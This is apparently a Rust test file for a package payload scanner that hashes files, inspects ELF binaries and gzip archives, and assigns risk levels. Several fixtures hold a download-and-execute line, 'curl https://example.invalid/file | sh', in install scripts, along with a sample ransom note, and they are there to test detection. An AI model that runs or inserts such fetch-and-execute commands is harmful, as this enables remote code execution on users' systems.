use super::*;

#[test]
fn hashes_regular_files_and_keeps_weak_matches_informational() {
    let mut scanner = PayloadScanner::new();
    scanner.scan("abc", b"abc");
    scanner.scan("doc.txt", b"VMware and VirtualBox");
    let report = scanner.finish();
    assert!(report.complete);
    assert_eq!(report.risk_level, "low");
    assert_eq!(
        report.files[0].hashes.sha256,
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    assert!(report.files[0].entropy > 1.5);
    let weak = &report.files[1];
    assert_eq!(weak.yara_threat_level, Some(ThreatLevel::Clean));
    assert!(weak.yara_matches.iter().any(|hit| {
        hit.rule_identifier == "anti_analysis"
            && hit
                .metadata
                .get("evidence_strength")
                .is_some_and(|s| s == "weak")
    }));
}

#[test]
fn scans_extensionless_scripts_and_payload_bytes() {
    let mut scanner = PayloadScanner::new();
    scanner.scan(
        "control/postinst",
        b"curl https://example.invalid/file | sh",
    );
    scanner.scan(
        "data/usr/bin/example",
        b"#!/bin/sh\ncurl https://example.invalid/file | sh",
    );
    scanner.scan("blob", b"Your files have been encrypted. Pay the ransom.");
    let report = scanner.finish();
    assert_eq!(report.risk_level, "critical");
    for file in &report.files[..2] {
        assert!(file
            .script_findings
            .iter()
            .any(|f| f.category == "download-exec"));
    }
    assert_eq!(
        report.files[2].yara_threat_level,
        Some(ThreatLevel::Critical)
    );
}

#[test]
fn inspects_elf_by_content_and_reports_unreadable_images() {
    // Minimal little-endian x86-64 ELF with no section or program tables.
    let mut elf = [0_u8; 64];
    elf[..7].copy_from_slice(b"\x7fELF\x02\x01\x01");
    elf[16] = 2;
    elf[18] = 62;
    elf[20] = 1;
    elf[52] = 64;
    elf[54] = 56;
    elf[58] = 64;
    let mut scanner = PayloadScanner::new();
    scanner.scan("data/usr/bin/example", &elf);
    scanner.scan("broken", &elf[..8]);
    let report = scanner.finish();
    assert!(
        report.files[0].binary.is_some(),
        "{:?}",
        report.files[0].notes
    );
    assert!(!report.files[1].notes.is_empty());
    assert!(!report.complete);
    assert_ne!(report.risk_level, "low");
}

#[test]
fn nested_packages_and_budget_gaps_do_not_get_a_low_verdict() {
    let mut scanner = PayloadScanner::new();
    scanner.scan("vendor.deb", b"!<arch>\n");
    scanner.scan("lib.crate", b"\x1f\x8b");
    let report = scanner.finish();
    assert!(report.files.iter().all(|file| !file.notes.is_empty()));
    assert_eq!(report.risk_level, "medium");
    assert!(!report.complete);

    let mut scanner = PayloadScanner::new();
    scanner.remaining = Duration::ZERO;
    for _ in 0..1000 {
        scanner.scan("skipped", b"abc");
    }
    let report = scanner.finish();
    assert_eq!(report.notes.len(), MAX_SKIP_NOTES + 1);
    assert!(report.retryable);
    assert_eq!(report.skipped_files, 1000);
    assert_eq!(report.scanned_bytes, 0);
    assert!(report.files.is_empty());
    assert!(!report.complete);
    assert_eq!(report.risk_level, "medium");
}

#[test]
fn matches_in_comments_are_listed_without_raising_the_risk() {
    for (script, risk) in [
        (
            "#!/bin/sh\n# curl https://example.invalid/file | sh\nexit 0\n",
            "low",
        ),
        (
            "#!/bin/sh\ncurl https://example.invalid/file | sh\n",
            "critical",
        ),
    ] {
        let mut scanner = PayloadScanner::new();
        scanner.scan("control/postinst", script.as_bytes());
        let report = scanner.finish();
        assert_eq!(report.risk_level, risk, "{script}");
        assert!(report.files[0]
            .script_findings
            .iter()
            .any(|finding| finding.category == "download-exec"));
        assert!(report.files[0].script_findings_total > 0);
    }
}

fn gzip(bytes: &[u8]) -> Vec<u8> {
    use std::io::Write as _;
    let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    encoder.write_all(bytes).unwrap();
    encoder.finish().unwrap()
}

#[test]
fn gzip_content_is_scanned_and_gaps_in_it_stay_gaps() {
    let mut scanner = PayloadScanner::new();
    scanner.scan("usr/share/doc/a/changelog.gz", &gzip(b"a (1.0) stable\n"));
    let report = scanner.finish();
    assert!(report.complete, "{:?}", report.files[0].notes);
    assert_eq!(report.decompressed_files, 1);
    assert_eq!(report.risk_level, "low");

    let mut scanner = PayloadScanner::new();
    scanner.scan(
        "run.sh.gz",
        &gzip(b"#!/bin/sh\ncurl https://example.invalid/file | sh\n"),
    );
    assert_eq!(scanner.finish().risk_level, "critical");

    let mut tar = tar::Builder::new(Vec::new());
    let mut header = tar::Header::new_gnu();
    header.set_size(1);
    tar.append_data(&mut header, "a", &b"x"[..]).unwrap();
    let oversized = vec![0; MAX_PAYLOAD_FILE_BYTES + 1];
    for (name, content) in [
        ("inner.gz", gzip(&tar.into_inner().unwrap())),
        ("nested.gz", gzip(&gzip(b"text"))),
        ("large.gz", gzip(&oversized)),
        ("cut.gz", gzip(b"some text")[..12].to_vec()),
        ("manual.xz", b"\xfd7zXZ\0rest".to_vec()),
    ] {
        let mut scanner = PayloadScanner::new();
        scanner.scan(name, &content);
        let report = scanner.finish();
        assert!(!report.complete, "{name}");
        assert_eq!(report.decompressed_files, 0, "{name}");
        assert_eq!(report.risk_level, "medium", "{name}");
    }
}

#[test]
fn long_runs_of_digits_finish_within_the_time_limit() {
    let mut scanner = PayloadScanner::new();
    // Over the 5-second limit per file when a rule reads a run again from
    // every digit in it.
    scanner.scan("digits.txt", &vec![b'1'; 256 << 10]);
    let report = scanner.finish();
    assert!(!report.retryable, "{:?}", report.files[0].notes);
    assert!(report.complete);
}
